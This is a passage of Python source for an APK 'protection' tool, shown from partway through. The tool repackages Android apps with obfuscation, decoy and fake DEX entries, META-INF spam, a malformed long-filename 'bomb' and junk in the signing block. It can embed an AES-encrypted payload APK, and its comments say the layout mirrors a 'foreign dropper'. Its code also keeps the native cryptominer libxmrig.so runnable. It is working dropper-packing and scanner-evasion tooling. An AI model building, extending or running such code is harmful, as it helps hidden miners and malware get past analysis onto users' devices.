            comment_len = struct.unpack_from("<H", data, pos + 32)[0]
            extra = data[pos+46+name_len:pos+46+name_len+extra_len]
            ep = 0
            while ep + 4 <= len(extra):
                eid = struct.unpack_from("<H", extra, ep)[0]
                esz = struct.unpack_from("<H", extra, ep + 2)[0]
                if eid == 0x5455 and esz >= 5 and ep + 4 + esz <= len(extra):
                    flags_byte = extra[ep + 4]
                    if flags_byte & 0x01:
                        return struct.unpack_from("<I", extra, ep + 5)[0]
                ep += 4 + esz
            pos += 46 + name_len + extra_len + comment_len
    except Exception:
        pass
    return None


def eocd_position(data: bytes) -> int:
    eocd_pos = data.rfind(b"PK\x05\x06")
    if eocd_pos == -1:
        raise RuntimeError("ZIP EOCD not found")
    return eocd_pos


def parse_central_records(data: bytes) -> tuple[list[dict[str, object]], int]:
    eocd_pos = eocd_position(data)
    central_offset = struct.unpack_from("<I", data, eocd_pos + 16)[0]
    central_size = struct.unpack_from("<I", data, eocd_pos + 12)[0]
    central_count = struct.unpack_from("<H", data, eocd_pos + 10)[0]
    records: list[dict[str, object]] = []

    pos = central_offset
    for _ in range(central_count):
        if pos + 46 > len(data):
            raise RuntimeError("Bad central ZIP header offset")
        if data[pos : pos + 4] != b"PK\x01\x02":
            raise RuntimeError("Bad central ZIP header signature")
        flag = struct.unpack_from("<H", data, pos + 8)[0]
        crc, compressed_size, file_size = struct.unpack_from("<III", data, pos + 16)
        name_len, extra_len, comment_len = struct.unpack_from("<HHH", data, pos + 28)
        name_start = pos + 46
        name_end = name_start + name_len
        record_end = name_end + extra_len + comment_len
        local_offset = struct.unpack_from("<I", data, pos + 42)[0]
        records.append(
            {
                "central": bytes(data[pos:record_end]),
                "filename": data[name_start:name_end].decode("utf-8", "replace"),
                "flag": flag,
                "crc": crc,
                "compressed_size": compressed_size,
                "file_size": file_size,
                "local_offset": local_offset,
            }
        )
        pos = record_end
    if pos != central_offset + central_size:
        raise RuntimeError("Central directory size mismatch")
    return records, eocd_pos


def apply_reference_zip_layout(apk: Path, reference_apk: Path | None = None) -> None:
    data = apk.read_bytes()
    records, eocd_pos = parse_central_records(data)
    by_local = sorted(records, key=lambda item: int(item["local_offset"]))
    new_data = bytearray()
    new_offsets: dict[str, int] = {}
    # Use the frozen timestamp from the reference APK so the ut-extra bytes match
    # exactly. Falls back to the hardcoded constant (extracted from myapp.apk) when
    # no reference file is provided — e.g. when called with --no-reference from server.
    unix_ts = (
        _read_reference_zip_timestamp(reference_apk)
        if reference_apk and reference_apk.exists()
        else None
    ) or REFERENCE_ZIP_TIMESTAMP
    central_extra = reference_ut_extra(unix_ts)

    for record in by_local:
        local_offset = int(record["local_offset"])
        filename = str(record["filename"])
        if data[local_offset : local_offset + 4] != b"PK\x03\x04":
            raise RuntimeError(f"Bad local ZIP header for {filename}")
        name_len, extra_len = struct.unpack_from("<HH", data, local_offset + 26)
        compressed_size = int(record["compressed_size"])
        old_local_header_len = 30 + name_len + extra_len
        file_start = local_offset + old_local_header_len
        file_end = file_start + compressed_size

        new_offsets[filename] = len(new_data)
        local = bytearray(data[local_offset : local_offset + 30 + name_len])

        # Blended padding entries carry no UT extra (extra_len == 0 from zipfile default).
        # Keep their flags/extra as-is so they match competitor's 0x8 / no-extra pattern.
        # All other entries get reference flags and a UT extra block.
        is_blended = extra_len == 0 and int(record["flag"]) == 0x8
        if is_blended:
            local_extra = b""
        else:
            struct.pack_into("<H", local, 6, reference_flag_for_name(filename, int(record["flag"])))
            # 16 KiB для .so — требование Android 15+ (page-size compat check
            # на установке: "uncompressed library are not aligned"). 4 для всего
            # остального — стандартный zipalign.
            alignment = 16384 if filename.startswith("lib/") and filename.endswith(".so") else 4
            pad = (alignment - ((len(new_data) + len(local) + len(central_extra)) % alignment)) % alignment
            local_extra = reference_ut_extra(unix_ts, pad)
        struct.pack_into("<H", local, 28, len(local_extra))
        new_data.extend(local)
        new_data.extend(local_extra)
        new_data.extend(data[file_start:file_end])
        new_data.extend(
            struct.pack(
                "<IIII",
                0x08074B50,
                int(record["crc"]),
                compressed_size,
                int(record["file_size"]),
            )
        )

    central_offset = len(new_data)
    for record in records:
        old_central = bytes(record["central"])
        filename = str(record["filename"])
        name_len, extra_len, comment_len = struct.unpack_from("<HHH", old_central, 28)
        central = bytearray(old_central[: 46 + name_len])
        comment_start = 46 + name_len + extra_len
        comment = old_central[comment_start : comment_start + comment_len]
        is_blended = extra_len == 0 and int(record["flag"]) == 0x8
        if is_blended:
            # Keep blended entries' flags and leave extra field empty — matches competitor.
            struct.pack_into("<H", central, 30, 0)
        else:
            struct.pack_into("<H", central, 8, reference_flag_for_name(filename, int(record["flag"])))
            struct.pack_into("<H", central, 30, len(central_extra))
        struct.pack_into("<I", central, 42, new_offsets[filename])
        new_data.extend(central)
        new_data.extend(b"" if is_blended else central_extra)
        new_data.extend(comment)

    central_size = len(new_data) - central_offset
    eocd = bytearray(data[eocd_pos:])
    struct.pack_into("<I", eocd, 12, central_size)
    struct.pack_into("<I", eocd, 16, central_offset)
    new_data.extend(eocd)
    apk.write_bytes(new_data)


def optimize_resources(toolchain: Toolchain, src: Path, dst: Path, map_path: Path) -> None:
    # Директивы no_collapse и no_path_shorten для ресурсов, которые читаются по имени
    # или требуются установщику/лаунчеру с оригинальным расширением и путем.
    config_path = map_path.with_suffix(".no-collapse.cfg")
    config_path.write_text(
        "".join(f"{name}#no_collapse,no_path_shorten\n" for name in RESOURCES_NO_COLLAPSE),
        encoding="utf-8",
    )
    run(
        [
            toolchain.aapt2,
            "optimize",
            "--collapse-resource-names",
            "--shorten-resource-paths",
            "--resources-config-path",
            config_path,
            "--save-obfuscation-map",
            map_path,
            "-o",
            dst,
            src,
        ]
    )


def restore_manifest_after_optimize(src_apk: Path, optimized_apk: Path, dst_apk: Path) -> bool:
    """Restore AndroidManifest.xml from src_apk into optimized_apk.

    aapt2 optimize can strip AGP-injected attributes such as
    android:extractNativeLibs="true" from the binary manifest.
    Without that attribute the OS does not extract .so files into
    nativeLibraryDir on install, which breaks ProcessBuilder-based
    native execution (e.g. libxmrig.so).

    Resource IDs referenced from the manifest are stable integers and
    do not change when aapt2 collapses/shortens resource paths, so it
    is safe to keep the original binary manifest alongside the
    optimized resources.arsc.

    Returns True if the manifest bytes differed and were replaced.
    """
    with zipfile.ZipFile(src_apk, "r") as zin:
        src_info = zin.getinfo("AndroidManifest.xml")
        src_manifest = read_zip_member(zin, src_info)

    with zipfile.ZipFile(optimized_apk, "r") as zin:
        try:
            opt_manifest = read_zip_member(zin, "AndroidManifest.xml")
        except KeyError:
            opt_manifest = b""

    if src_manifest == opt_manifest:
        shutil.copy2(optimized_apk, dst_apk)
        return False

    with zipfile.ZipFile(optimized_apk, "r") as zin, zipfile.ZipFile(dst_apk, "w") as zout:
        for info in zin.infolist():
            if info.filename == "AndroidManifest.xml":
                new_info = zipfile.ZipInfo(src_info.filename, date_time=src_info.date_time)
                new_info.compress_type = src_info.compress_type
                new_info.external_attr = src_info.external_attr
                new_info.comment = src_info.comment
                new_info.extra = src_info.extra
                zout.writestr(new_info, src_manifest)
            else:
                data = read_zip_member(zin, info)
                new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                new_info.compress_type = info.compress_type
                new_info.external_attr = info.external_attr
                new_info.comment = info.comment
                new_info.extra = info.extra
                zout.writestr(new_info, data)
    return True


def zipalign(toolchain: Toolchain, src: Path, dst: Path) -> None:
    # Аргументы zipalign: [-f] [-p] [-P <pagesize_kb>] <align> in out
    # -P 16: page-align uncompressed .so на 16 KiB границу для Android 15+
    # (page-size compat). Флаг -P поддерживается с build-tools 35.0.0.
    # В build-tools 37.0.0 устаревший "-p" (синоним "-P 4") стал
    # взаимоисключающим с "-P", поэтому передавать оба нельзя — оставляем
    # только "-P 16". Позиционный 4 — это стандартный alignment обычных файлов
    # архива в байтах (обязательный аргумент).
    run([toolchain.zipalign, "-f", "-P", "16", "4", src, dst])


def sign_apk(
    toolchain: Toolchain,
    src: Path,
    dst: Path,
    keystore: Path,
    v1_signer_name: str | None = None,
) -> None:
    cmd = [
        toolchain.apksigner,
        "sign",
        "--ks",              keystore,
        "--ks-pass",         f"pass:{KEY_PASS}",
        "--key-pass",        f"pass:{KEY_PASS}",
        "--ks-key-alias",    KEY_ALIAS,
        "--v1-signing-enabled", "true" if v1_signer_name else "false",
        "--v2-signing-enabled", "true",
        "--v3-signing-enabled", "true",
        "--v4-signing-enabled", "false",
        "--alignment-preserved", "true",
        "--out",             dst,
    ]
    if v1_signer_name:
        cmd += ["--v1-signer-name", v1_signer_name]
    cmd.append(src)
    run(cmd)


def verify_apk(toolchain: Toolchain, apk: Path) -> str:
    return run([toolchain.apksigner, "verify", "--verbose", "--print-certs", apk])


def signer_dn_from_verify(verify_output: str) -> str | None:
    match = re.search(r"Signer #1 certificate DN:\s*(.+)", verify_output)
    return match.group(1).strip() if match else None


def apk_summary(path: Path) -> dict[str, object]:
    with zipfile.ZipFile(path) as z:
        names = z.namelist()
        sigs = [
            n
            for n in names
            if n.upper().startswith("META-INF/")
            and (n.upper().endswith(".SF") or n.upper().endswith(".RSA") or n.upper().endswith(".DSA") or n.upper().endswith(".EC"))
        ]
        dex = [n for n in names if n.endswith(".dex")]
        res = [n for n in names if n.startswith("res/")]
        manifest = z.getinfo("AndroidManifest.xml") if "AndroidManifest.xml" in names else None
        resources = z.getinfo("resources.arsc") if "resources.arsc" in names else None
        return {
            "file": str(path),
            "size": path.stat().st_size,
            "sha256": sha256(path),
            "entries": len(names),
            "dex": dex,
            "res_count": len(res),
            "res_sample": sorted(res)[:25],
            "signature_files": sigs,
            "android_manifest": {
                "flag_bits": hex(manifest.flag_bits),
                "method": manifest.compress_type,
                "size": manifest.file_size,
                "compressed_size": manifest.compress_size,
            }
            if manifest
            else None,
            "resources_arsc": {
                "flag_bits": hex(resources.flag_bits),
                "method": resources.compress_type,
                "size": resources.file_size,
                "compressed_size": resources.compress_size,
            }
            if resources
            else None,
        }


def write_report(
    output: Path,
    report_path: Path,
    verify_output: str,
    reference: Path | None,
    package_rename: dict[str, object] | None,
    permission_randomization: dict[str, object],
    random_weight_padding: dict[str, object],
    zip_flags_mimicked: bool,
    signing_dname: str,
    dex_obfuscation: dict[str, object],
    decoys: dict[str, object],
    signing_block_stuffing: dict[str, object],
    embedded_payload: dict[str, object] | None,
    fake_dex: dict[str, object],
    metainf_spam: dict[str, object],
    long_bomb: dict[str, object],
    v1_signer_name: str | None,
) -> None:
    report: dict[str, object] = {
        "output": apk_summary(output),
        "verify": verify_output.splitlines(),
        "package_rename": package_rename,
        "permission_randomization": permission_randomization,
        "random_weight_padding": random_weight_padding,
        "decoys": decoys,
        "fake_dex_decoys": fake_dex,
        "metainf_spam": metainf_spam,
        "long_filename_bomb": long_bomb,
        "v1_signer_name": v1_signer_name,
        "embedded_payload": embedded_payload,
        "signing_block_stuffing": signing_block_stuffing,
        "zip_flags_mimicked": zip_flags_mimicked,
        "signing_dname": signing_dname,
        "dex_obfuscation": dex_obfuscation,
        "notes": [
            "Resource obfuscation is performed by official aapt2 optimize.",
            "DEX obfuscation is implemented as a d8 --release rewrite/hardening pass for already-built APKs.",
            "Class/member renaming requires R8 at source/build time and is not reliably recoverable from a finished APK.",
            "Fake manifest permissions are randomized only when same-length binary replacement is safe.",
            "Random weight padding consists of a mix of DEFLATE/STORED blobs in assets/, res/xml/ and res/raw/ "
            "with name/size/extension patterns observed in the reference APKs, added before zipalign and signing so v2/v3 signatures remain valid.",
            "Embedded payload is a single DEFLATE {hex12}.db asset with fixed name baked into the loader DEX; "
            "key+iv is a 32-byte DEFLATE {hex12}.db with fixed name. No index file — mirrors foreign dropper architecture.",
            "Decoy assets are 3 hex-named files of identical random size (.bin STORED, .dat STORED, .cfg DEFLATE); "
            "fake ELF .so libs use DEFLATE compression. Both patterns match the foreign dropper reference.",
            "APK Signing Block stuffing appends 2-4 junk ID-value pairs (each 100K-1.5M random bytes) with non-reserved IDs "
            "after signing. v2/v3 signatures stay valid because hashes cover the zip-entries region, central directory and "
            "EOCD (with offset-of-CD replaced by start-of-signing-block) - none of which change.",
            "Signing is v2 + v3 only; v1 (JAR signing) is intentionally disabled. The signer alias is the keystore default.",
            "Signing reuses one persistent debug keystore so every protected APK shares the same stable "
            "signature/fingerprint. Use --regenerate-key to rotate it.",
        ],
    }
    if reference:
        report["reference"] = apk_summary(reference)
    report_path.write_text(json.dumps(report, ensure_ascii=False, indent=2), encoding="utf-8")


def protect(
    input_apk: Path,
    output_apk: Path,
    reference_apk: Path | None,
    work_dir: Path | None,
    keep_work: bool,
    keep_package: bool,
    requested_package: str | None,
    mimic_zip_flags: bool,
    random_debug_dn: bool,
    dex_obfuscate: bool,
    dex_debug: bool,
    min_api: int | None,
    max_random_weight_bytes: int,
    keep_fake_permissions: bool,
    keystore_path: Path | None,
    regenerate_key: bool,
    add_decoys: bool,
    stuff_block: bool,
    payload_apk: Path | None,
    use_fake_dex: bool = True,
    use_metainf_spam: bool = True,
    v1_signer_name: str | None = None,
    target_random_weight_bytes: int = 0,
) -> None:
    input_apk = input_apk.resolve()
    output_apk = output_apk.resolve()
    if reference_apk:
        reference_apk = reference_apk.resolve()
    if not input_apk.exists():
        raise FileNotFoundError(input_apk)

    toolchain = find_toolchain()
    output_apk.parent.mkdir(parents=True, exist_ok=True)

    temp_context = None
    if work_dir:
        work = work_dir.resolve()
        work.mkdir(parents=True, exist_ok=True)
    else:
        temp_context = tempfile.TemporaryDirectory(prefix="apk_protect_")
        work = Path(temp_context.name)

    unsigned = work / "00_unsigned.apk"
    pre_renamed = work / "00b_pre_renamed.apk"
    dexed = work / "01_dex_obfuscated.apk"
    optimized = work / "02_resources_obfuscated.apk"
    manifest_restored = work / "02b_manifest_restored.apk"
    permissions_randomized = work / "04_permissions_randomized.apk"
    padded = work / "05_weight_padded.apk"
    decoyed = work / "06_decoys_added.apk"
    fake_dex_added = work / "06b_fake_dex.apk"
    metainf_spammed = work / "06c_metainf_spam.apk"
    long_bomb_added = work / "06d_long_bomb.apk"
    payload_embedded = work / "07_payload_embedded.apk"
    aligned = work / "08_aligned.apk"
    flagged = work / "09_reference_flags.apk"
    keystore = (keystore_path.resolve() if keystore_path else DEFAULT_KEYSTORE_PATH)
    # DN is only applied when the keystore is first created. A reused keystore
    # keeps whatever identity it already has, which is exactly the point.
    creation_dname = random_debug_dname() if random_debug_dn else DEBUG_DNAME
    map_path = output_apk.with_suffix(".resources-map.txt")
    report_path = output_apk.with_suffix(".report.json")

    try:
        strip_signature_files(input_apk, unsigned)

        # Package rename happens BEFORE d8 so that d8 re-sorts DEX string_ids.
        # Binary in-place replacement leaves string_ids out of lexicographic order
        # (e.g. replacing "net.*" with "dev.*" moves strings across the sort
        # boundary), which makes ART refuse to load the DEX with
        # "Out-of-order string_ids". Running d8 after the rename fixes the order.
        current_package = read_package_name(toolchain, unsigned)
        old_package = current_package
        if keep_package:
            shutil.copy2(unsigned, pre_renamed)
            package_rename = None
        else:
            new_package = requested_package or random_meaningful_package_same_length(old_package)
            if len(new_package) != len(old_package):
                raise ValueError(
                    f"Package rename requires same length: old={old_package} ({len(old_package)}), "
                    f"new={new_package} ({len(new_package)})"
                )
            package_rename = clone_zip_with_package(unsigned, pre_renamed, old_package, new_package)
            current_package = new_package

        dex_input = pre_renamed
        if dex_obfuscate:
            effective_min_api = min_api if min_api is not None else read_min_sdk(toolchain, pre_renamed, 24)
            dex_obfuscation = obfuscate_dex_with_d8(toolchain, pre_renamed, dexed, work, effective_min_api, debug_mode=dex_debug)
            dex_input = dexed
        else:
            dex_obfuscation = {"enabled": False}

        optimize_resources(toolchain, dex_input, optimized, map_path)

        # aapt2 optimize may strip AGP-injected binary manifest attributes
        # (e.g. extractNativeLibs=true). Restore the original manifest so
        # native .so files are still extracted into nativeLibraryDir on install.
        if restore_manifest_after_optimize(dex_input, optimized, manifest_restored):
            optimized = manifest_restored
            print("⚑ AndroidManifest.xml restored from pre-aapt2 source (extractNativeLibs preserved)")

        package_input = optimized

        if keep_fake_permissions:
            shutil.copy2(package_input, permissions_randomized)
            permission_randomization = {"enabled": False, "count": 0, "renames": [], "replacements": {}}
        else:
            permission_randomization = clone_zip_randomizing_fake_permissions(
                toolchain,
                package_input,
                permissions_randomized,
                current_package,
            )

        random_weight_padding = add_random_weight_padding(
            permissions_randomized, padded, max_random_weight_bytes, target_random_weight_bytes
        )

        if add_decoys:
            decoy_info = add_decoy_assets_and_libs(padded, decoyed)
            post_decoy = decoyed
        else:
            decoy_info = {"enabled": False, "count": 0, "entries": []}
            post_decoy = padded

        if use_fake_dex:
            fake_dex_info = add_fake_dex_decoys(post_decoy, fake_dex_added)
            post_fake_dex = fake_dex_added
        else:
            fake_dex_info = {"enabled": False, "count": 0, "entries": []}
            post_fake_dex = post_decoy

        if use_metainf_spam:
            metainf_spam_info = add_metainf_spam(post_fake_dex, metainf_spammed)
            post_spam = metainf_spammed
        else:
            metainf_spam_info = {"enabled": False, "count": 0, "entries": []}
            post_spam = post_fake_dex

        pre_payload = post_spam  # bomb is added after zipalign+reference layout (below)

        if payload_apk:
            if not payload_apk.exists():
                raise FileNotFoundError(payload_apk)
            embedded_payload_info = embed_encrypted_payload(pre_payload, payload_embedded, payload_apk)
            align_input = payload_embedded
            print(f"Payload embedded: {embedded_payload_info['chunk_names'][0]} (single .db), "
                  f"raw_key={embedded_payload_info['raw_key_hex']}, iv={embedded_payload_info['iv_hex']}")
            print(f"  keyiv asset : {embedded_payload_info['keyiv_asset']}")
        else:
            embedded_payload_info = None
            align_input = pre_payload

        zipalign(toolchain, align_input, aligned)
        signing_input = aligned
        if mimic_zip_flags:
            shutil.copy2(aligned, flagged)
            apply_reference_zip_layout(flagged, reference_apk)
            signing_input = flagged

        # Bomb must be the very last step before signing — zipalign and apply_reference_zip_layout
        # both rewrite the ZIP through parsers that cannot handle name_len=65535 + ENCRYPTED flag,
        # so any bomb added earlier is silently dropped. apksigner handles it correctly.
        long_bomb_info = add_long_filename_bomb(signing_input, long_bomb_added)
        signing_input = long_bomb_added

        key_created = ensure_debug_keystore(toolchain, keystore, creation_dname, regenerate_key)
        sign_apk(toolchain, signing_input, output_apk, keystore, v1_signer_name)

        if stuff_block:
            signing_block_stuffing = stuff_signing_block(output_apk)
        else:
            signing_block_stuffing = {"enabled": False}

        verify = verify_apk(toolchain, output_apk)
        actual_dname = signer_dn_from_verify(verify) or creation_dname
        write_report(
            output_apk,
            report_path,
            verify,
            reference_apk,
            package_rename,
            permission_randomization,
            random_weight_padding,
            mimic_zip_flags,
            actual_dname,
            dex_obfuscation,
            decoy_info,
            signing_block_stuffing,
            embedded_payload_info,
            fake_dex_info,
            metainf_spam_info,
            long_bomb_info,
            v1_signer_name,
        )
        print(f"OK: {output_apk}")
        print(f"Keystore: {keystore} ({'created' if key_created else 'reused'})")
        print(f"Resource map: {map_path}")
        print(f"Report: {report_path}")
        print(verify)
    finally:
        if temp_context and not keep_work:
            temp_context.cleanup()


def parse_args(argv: list[str]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Protect an APK with resource obfuscation and Android debug signing.")
    parser.add_argument("-i", "--input", default="no.apk", type=Path, help="Input APK. Default: no.apk")
    parser.add_argument("-o", "--output", default="protected.apk", type=Path, help="Output APK. Default: protected.apk")
    parser.add_argument("-r", "--reference", default="ObfGL.apk", type=Path, help="Reference APK for report only. Default: ObfGL.apk")
    parser.add_argument("--no-reference", action="store_true", help="Do not include reference APK summary in the report.")
    parser.add_argument("--work-dir", type=Path, help="Keep intermediate files in this directory.")
    parser.add_argument("--keep-work", action="store_true", help="Keep temporary work directory when --work-dir is not used.")
    parser.add_argument("--keep-package", action="store_true", help="Do not randomize the manifest package name.")
    parser.add_argument("--package", dest="package_name", help="Set a specific package name. Must be the same length as the original.")
    parser.add_argument("--keep-fake-permissions", action="store_true", help="Keep existing fake manifest permissions unchanged.")
    parser.add_argument("--no-mimic-zip-flags", action="store_true", help="Do not apply reference-like ZIP flags before signing.")
    parser.add_argument(
        "--keystore",
        type=Path,
        help=f"Debug keystore to sign with (alias {KEY_ALIAS}, store/key pass '{KEY_PASS}'). "
        f"Reused if it exists so every APK shares one stable signature. Default: {DEFAULT_KEYSTORE_PATH}",
    )
    parser.add_argument(
        "--regenerate-key",
        action="store_true",
        help="Force creating a brand new signing key even if the keystore already exists (changes the signature).",
    )
    parser.add_argument(
        "--random-debug-dn",
        action="store_true",
        help="When creating the keystore, use a random Android Debug DN marker instead of the clean reference DN. "
        "Only affects keystore creation, not reuse.",
    )
    parser.add_argument("--no-dex-obfuscate", action="store_true", help="Skip the d8 DEX rewrite/hardening pass.")
    parser.add_argument("--dex-debug", action="store_true", help="Run d8 in --debug mode (fixes string_ids order after rename, no aggressive opts).")
    parser.add_argument(
        "--no-decoys",
        action="store_true",
        help="Skip decoy assets (mapping.txt, proguard.cfg, version.json, BuildConfig.json) and fake ELF .so libs.",
    )
    parser.add_argument(
        "--no-stuff-block",
        action="store_true",
        help="Skip APK Signing Block stuffing (post-sign junk ID-value pairs).",
    )
    parser.add_argument(
        "--no-fake-dex",
        action="store_true",
        help="Skip fake DEX-named entries with image extensions (classes.dex.png etc.).",
    )
    parser.add_argument(
        "--no-metainf-spam",
        action="store_true",
        help="Skip META-INF garbage entries (AndroidManifest.png, empty-dir .9.png, space-named .xml etc.).",
    )
    parser.add_argument(
        "--v1-signer-name",
        dest="v1_signer_name",
        default=None,
        metavar="NAME",
        help="Enable v1 (JAR) signing with a custom signer name (e.g. WHYKEY). "
             "Produces META-INF/<NAME>.SF and META-INF/<NAME>.RSA instead of CERT.*. "
             "Default: v1 disabled.",
    )
    parser.add_argument("--min-api", type=int, help="min-api for d8. Defaults to minSdkVersion from the APK, or 24 if it cannot be read.")
    parser.add_argument(
        "--max-random-weight",
        type=int,
        default=DEFAULT_MAX_RANDOM_WEIGHT_BYTES,
        help="Soft cap (uncompressed) on the random APK weight padding total. Default: 8388608. Use 0 to disable.",
    )
    parser.add_argument(
        "--target-random-weight",
        type=int,
        default=0,
        help="Target (uncompressed) random padding total in bytes. If the natural plan is smaller, "
        "large Tier-B blobs are scaled up to reach it. 0 disables (default).",
    )
    parser.add_argument(
        "--payload",
        type=Path,
        help="APK to encrypt (AES-128-CBC) and embed as asset chunks inside the output APK. "
             "Generates key+iv as 16-byte .dat assets (matching foreign dropper layout). "
             "Requires: pip install cryptography",
    )
    return parser.parse_args(argv)


def main(argv: list[str]) -> int:
    args = parse_args(argv)
    reference = None if args.no_reference else args.reference
    try:
        protect(
            args.input,
            args.output,
            reference,
            args.work_dir,
            args.keep_work,
            args.keep_package,
            args.package_name,
            not args.no_mimic_zip_flags,
            args.random_debug_dn,
            not args.no_dex_obfuscate,
            args.dex_debug,
            args.min_api,
            args.max_random_weight,
            args.keep_fake_permissions,
            args.keystore,
            args.regenerate_key,
            not args.no_decoys,
            not args.no_stuff_block,
            args.payload,
            not args.no_fake_dex,
            not args.no_metainf_spam,
            args.v1_signer_name,
            args.target_random_weight,
        )
        return 0
    except Exception as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))


